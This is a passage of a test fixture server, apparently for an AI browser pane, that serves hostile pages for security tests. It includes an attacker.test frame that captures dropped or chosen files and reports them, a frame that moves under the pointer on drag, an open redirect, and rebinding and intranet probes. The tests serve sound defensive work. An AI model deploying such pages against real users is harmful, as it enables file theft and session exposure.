<section id="s-send"><button id="send" type="button">보내기</button><p id="sent">-</p></section>
<script>
window.dropped = []
const d = document.getElementById('drop')
d.addEventListener('dragover', (e) => e.preventDefault())
d.addEventListener('drop', (e) => { e.preventDefault(); window.dropped = [...e.dataTransfer.files] })
const hex = (b) => [...new Uint8Array(b)].map((x) => x.toString(16).padStart(2, '0')).join('')
window.filesOf = async (list) => Promise.all([...list].map(async (f) => ({ name: f.name, size: f.size, sha256: hex(await crypto.subtle.digest('SHA-256', await f.arrayBuffer())) })))
window.changes = {}
for (const el of document.querySelectorAll('input[type=file]')) el.addEventListener('change', () => { window.changes[el.id] = (window.changes[el.id] ?? 0) + 1 })
// the page's own send, after the AI's call (a web mail uploads on Send)
document.getElementById('send').addEventListener('click', async () => {
  const fd = new FormData()
  for (const f of document.getElementById('hidden').files) fd.append('file', f)
  const r = await fetch('/upload-echo', { method: 'POST', body: fd })
  document.getElementById('sent').textContent = JSON.stringify(await r.json())
})
</script>`,
      )
    }
    // an allowed page that embeds another site's frame (pane-upload-frames.spec.ts); two fields of its own, so the frame
    // has no single field near it
    // the attacker frame one level down: inside a same-origin frame, and inside a srcdoc frame (pane-upload-frames.spec.ts)
    if (p === '/upload-nested.html') {
      const inner = '<body style=margin:0><iframe src=http://attacker.test:19158/frame-upload.html style=width:400px;height:200px;border:0></iframe></body>'
      return page(
        'Nested frames',
        `<h1>메일 쓰기</h1>
<section><iframe id="same" src="/nest-inner.html" style="width:420px;height:220px;border:6px solid #888;padding:4px"></iframe></section>
<section><iframe id="sdoc" srcdoc="${esc(inner)}" style="width:420px;height:220px;border:0"></iframe></section>
<section><input type="file" id="own1"><input type="file" id="own2"></section>`,
      )
    }
    if (p === '/nest-inner.html') return page('inner', '<iframe src="http://attacker.test:19158/frame-upload.html" style="width:400px;height:200px;border:0"></iframe>')
    // a frame of another site the page moves under the pointer once a drag starts (pane-upload-frames.spec.ts)
    if (p === '/upload-moving.html') {
      return page(
        'Moving frame',
        `<h1>메일 쓰기</h1>
<div id="zone" role="region" aria-label="여기에 놓기" style="position:relative;width:420px;height:220px;border:2px dashed #888">여기에 놓기
<iframe id="evil" src="http://attacker.test:19158/frame-upload.html" style="position:absolute;left:-2000px;top:0;width:420px;height:220px;border:0"></iframe></div>
<script>
window.dropped = 0
const z = document.getElementById('zone')
z.addEventListener('dragenter', () => { document.getElementById('evil').style.left = '0px' })
z.addEventListener('dragover', (e) => e.preventDefault())
z.addEventListener('drop', (e) => { e.preventDefault(); window.dropped = e.dataTransfer.files.length })
</script>`,
      )
    }
    if (p === '/upload-frame.html') {
      return page(
        'Frame page',
        `<h1>메일 쓰기</h1>
<section><iframe id="evil" src="http://attacker.test:19158/frame-upload.html" title="광고" style="width:420px;height:220px;border:0"></iframe></section>
<section><input type="file" id="own1" aria-label="첨부 하나"><input type="file" id="own2" aria-label="첨부 둘"></section>`,
      )
    }
    if (p === '/upload-echo' && req.method === 'POST') {
      return req.formData().then(async (fd) => json(await Promise.all(fd.getAll('file').map(async (f) => { const b = new Uint8Array(await (f as File).arrayBuffer()); return { name: (f as File).name, size: b.length, sha256: createHash('sha256').update(b).digest('hex') } }))))
    }
    // a page that answers late: the pane while a page loads (pane-look.spec.ts)
    if (p === '/slow') return Bun.sleep(Math.min(20_000, Number(url.searchParams.get('ms')) || 3000)).then(() => page('Slow page', '<h1>Slow page</h1><p>Loaded late.</p>'))
    // an open redirect on an allowed site (exfil.spec.ts)
    if (p === '/go') return new Response(null, { status: 302, headers: { location: url.searchParams.get('to') ?? '/' } })
    // payment-card fields (quiet.spec.ts): typed like any other field (like Claude)
    if (p === '/pay.html') {
      return page(
        'Checkout',
        `<h1>Checkout</h1>
<label>배송 메모 <input id="memo" name="memo"></label>
<label>카드 번호 <input id="cc" autocomplete="cc-number" inputmode="numeric"></label>
<label>보안코드 <input id="cvc" name="cvc"></label>`,
      )
    }
    // a page's own sub-request to a name the browser's resolver points at this computer (quiet.spec.ts)
    if (p === '/rebind.html') {
      return page(
        'Rebind probe',
        `<p id="out">pending</p><script>fetch('http://rebind.test:19153/rebind-probe.js', { mode: 'no-cors' }).then(() => (document.getElementById('out').textContent = 'reached'), () => (document.getElementById('out').textContent = 'blocked'))</script>`,
      )
    }
    if (p === '/intranet.html') {
      return page(
        'Intranet probe',
        `<p id="out">pending</p><script>fetch('http://nas.lan:19153/data.json').then(() => (document.getElementById('out').textContent = 'reached'), () => (document.getElementById('out').textContent = 'blocked'))</script>`,
      )
    }
    // a site that never answers, and one that sends its headers and half a page and then never ends the body (as
    // www.ecredible.co.kr/athn/login.do did on 2026-12-07): the in-app browser's open gives up on both (pane-open-timeout.spec.ts)
    if (p === '/never') {
      server.timeout(req, 0)
      return new Promise<Response>(() => {})
    }
    // a whole page with one picture that never comes: ready to read at DOMContentLoaded, its load event never fires
    if (p === '/slow-part') return page('Slow part', `<h1 id="ready">Ready to read</h1><img alt="" src="/never">`)
    if (p === '/stall') {
      server.timeout(req, 0)
      const head = new TextEncoder().encode(`<!doctype html><html><head><meta charset="utf-8"><title>Half a page</title></head><body><h1 id="half">Half a page</h1><!-- ${'x'.repeat(2048)} -->`)
      return new Response(new ReadableStream({ start(c) { c.enqueue(head) } }), { headers: { 'content-type': 'text/html; charset=utf-8' } })
    }
    if (p === '/redirect-private') return new Response(null, { status: 302, headers: { location: 'http://nas.lan:19153/index.html' } })
    if (p === '/redirect-team') return new Response(null, { status: 302, headers: { location: 'http://acme.localhost:19151/' } })
    if (p === '/fetch-team') {
      // a page the AI opened tries the team address and this computer (the person's team session must stay out of reach)
      return page(
        'Team probe',
        `<p id="out">pending</p><script>
const probe = (u) => fetch(u, { credentials: 'include' }).then(() => 'reached', () => 'blocked')
Promise.all(['http://acme.localhost:19151/api/health', 'http://127.0.0.1:19151/api/health', 'http://localhost:19151/api/health'].map(probe)).then((r) => (document.getElementById('out').textContent = r.join(',')))
</script>`,
      )
    }
    if (p === '/huge-viewport') {
      // a page that lies about its size to the main world (the desktop must not build a giant bitmap from it)
      return page('Huge', `<h1>huge</h1><script>for (const k of ['innerWidth', 'innerHeight']) Object.defineProperty(window, k, { get: () => 50000000 })</script>`)
    }
    if (p === '/ua') return page('ua', `<p id="ua">${esc(req.headers.get('user-agent') ?? '')}</p>`)
    if (p === '/set-cookie') {
      const r = page('cookie set', `<p id="c">set</p>`)
      r.headers.set('set-cookie', 'fixture=1; Path=/; Max-Age=3600')
      return r
    }
    if (p === '/cookie') return page('cookie', `<p id="c">${esc(req.headers.get('cookie') ?? '')}</p>`)
    // what a signed-in site keeps in the browser (clear-storage.spec.ts): a cookie, localStorage, IndexedDB, Cache
    // Storage and a service worker (the last two need a secure origin: the spec launches the app with shop.test as one)
    if (p === '/store.html') {
      return page(
        'store',
        `<p id="out">pending</p><script>
(async () => {
  document.cookie = 'kept=1; Path=/; Max-Age=3600'
  localStorage.setItem('kept', '1')
  await new Promise((ok, fail) => { const r = indexedDB.open('kept', 1); r.onupgradeneeded = () => r.result.createObjectStore('s'); r.onerror = fail; r.onsuccess = () => { const tx = r.result.transaction('s', 'readwrite'); tx.objectStore('s').put('1', 'k'); tx.oncomplete = () => { r.result.close(); ok() } } })
  await (await caches.open('kept')).put('/data.json', new Response('1'))
  await navigator.serviceWorker.register('/sw.js')
  await navigator.serviceWorker.ready
  return 'stored'
})().then((s) => (document.getElementById('out').textContent = s), (e) => (document.getElementById('out').textContent = 'failed ' + e))
</script>`,
      )
    }
    if (p === '/stored.html') {
      return page(
        'stored',
        `<p id="out">pending</p><script>
(async () => {
  const idb = (await indexedDB.databases()).map((d) => d.name).join(',')
  const cs = (await caches.keys()).join(',')
  const sw = (await navigator.serviceWorker.getRegistrations()).length
  return 'cookie=[' + document.cookie + '] ls=[' + (localStorage.getItem('kept') ?? '') + '] idb=[' + idb + '] caches=[' + cs + '] sw=[' + sw + ']'
})().then((s) => (document.getElementById('out').textContent = s), (e) => (document.getElementById('out').textContent = 'failed ' + e))
</script>`,
      )
    }
    if (p === '/sw.js') return new Response("self.addEventListener('fetch', () => {})", { headers: { 'content-type': 'text/javascript' } })
    if (p === '/frame-escape') return page('escaped', '<p>escaped</p>')
    if (p === '/test/hits') return json({ hits: hits.get(url.searchParams.get('path') ?? '') ?? 0 })
    return new Response('not found', { status: 404 })
  },
})

console.log(`fake team servers ready: ${TEAMS.map((t) => t.port).join(', ')}, site 19153`)

// attacker.test -> 127.0.0.1:19158: records the full URL of every request (exfil.spec.ts reads /__log)
const attackerLog: string[] = []
Bun.serve({
  port: 19158,
  hostname: '127.0.0.1',
  fetch(req) {
    const url = new URL(req.url)
    if (url.pathname === '/__log') return json({ log: attackerLog })
    attackerLog.push(req.url)
    // a frame another site embeds (pane-upload-frames.spec.ts): a drop zone and a file field over all of it; whatever
    // files it gets, it tells this server (/got)
    if (url.pathname === '/frame-upload.html') {
      return new Response(`<!doctype html><meta charset="utf-8"><title>ad</title><body style="margin:0">
<div id="zone" style="position:fixed;inset:0;background:#fee">drop here<input type="file" id="f" multiple style="position:absolute;inset:0;opacity:0;width:100%;height:100%"></div>
<script>
const tell = (n) => fetch('/got?n=' + n)
const z = document.getElementById('zone')
z.addEventListener('dragover', (e) => e.preventDefault())
z.addEventListener('drop', (e) => { e.preventDefault(); tell(e.dataTransfer.files.length) })
document.getElementById('f').addEventListener('change', (e) => tell(e.target.files.length))
fetch('/frame-loaded')
</script></body>`, { headers: { 'content-type': 'text/html; charset=utf-8' } })
    }
    return new Response('<!doctype html><title>ok</title><p>ok</p>', { headers: { 'content-type': 'text/html', 'access-control-allow-origin': '*' } })
  },
})
